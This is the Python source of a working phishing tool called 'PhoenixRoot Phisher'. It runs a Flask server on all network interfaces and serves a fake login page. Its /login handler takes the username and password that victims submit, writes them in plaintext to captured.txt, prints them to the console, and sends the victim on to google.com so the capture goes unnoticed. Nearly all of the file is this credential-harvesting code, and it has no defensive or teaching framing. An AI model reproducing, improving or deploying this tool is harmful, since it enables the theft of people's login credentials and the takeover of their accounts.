import os
import sys
import time
import argparse
from flask import Flask, render_template, request, redirect
from rich.console import Console
from rich.text import Text
from rich.panel import Panel
from rich.table import Table
import logging

# Disable Flask default logging for a cleaner CLI
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)

console = Console()
app = Flask(__name__)

# Global variable to store current template path
current_template = "generic"

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear()
    message = "Welcome Mr. fury577"
    colors = ["red", "gold1"]
    styled_text = Text()
    for i, char in enumerate(message):
        color = colors[i % 2]
        styled_text.append(char, style=f"bold {color}")
        console.print(styled_text, end="\r", soft_wrap=True)
        time.sleep(0.02)
    console.print("\n")
    time.sleep(0.3)
    console.rule("[bold red]PhoenixRoot Phishing Framework")

@app.route('/')
def index():
    return render_template(f'{current_template}/index.html')

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username')
    password = request.form.get('password')
    
    timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
    log_entry = f"[{timestamp}] Template: {current_template} | User: {username} | Pass: {password}\n"
    
    with open("captured.txt", "a") as f:
        f.write(log_entry)
    
    console.print(f"\n[bold green][+] DATA CAPTURED![/bold green]")
    console.print(f"[bold yellow]Username:[/bold yellow] {username}")
    console.print(f"[bold yellow]Password:[/bold yellow] {password}")
    
    # Redirect to a real site after "login"
    return redirect("https://google.com")

def start_server(port):
    console.print(f"\n[bold cyan][*] Starting PhoenixRoot Phisher on port {port}...[/bold cyan]")
    console.print(f"[bold cyan][*] Local URL: http://127.0.0.1:{port}[/bold cyan]")
    console.print(f"[bold red][!] Press Ctrl+C to stop and view captured data.[/bold red]\n")
    app.run(port=port, host='0.0.0.0')

def main():
    global current_template
    parser = argparse.ArgumentParser(description="PhoenixRoot Phisher - Phishing Framework")
    parser.add_argument("-p", "--port", type=int, default=8080, help="Port to run the server on (default: 8080)")
    parser.add_argument("-t", "--template", help="Phishing template to use (generic, etc.)")
    args = parser.parse_args()

    banner()
    
    templates = ["generic"] # Add more as we create them
    
    if args.template and args.template in templates:
        current_template = args.template
    else:
        console.print("[bold cyan]Available Templates:[/bold cyan]")
        for i, t in enumerate(templates, 1):
            console.print(f"{i}. {t}")
        
        choice = input("\n[?] Select a template (default: 1): ")
        if choice.isdigit() and 1 <= int(choice) <= len(templates):
            current_template = templates[int(choice)-1]

    try:
        start_server(args.port)
    except KeyboardInterrupt:
        console.print("\n[bold red][!] Server stopped.[/bold red]")
        if os.path.exists("captured.txt"):
            console.print("[bold green][*] Captured data saved in captured.txt[/bold green]")

if __name__ == "__main__":
    main()
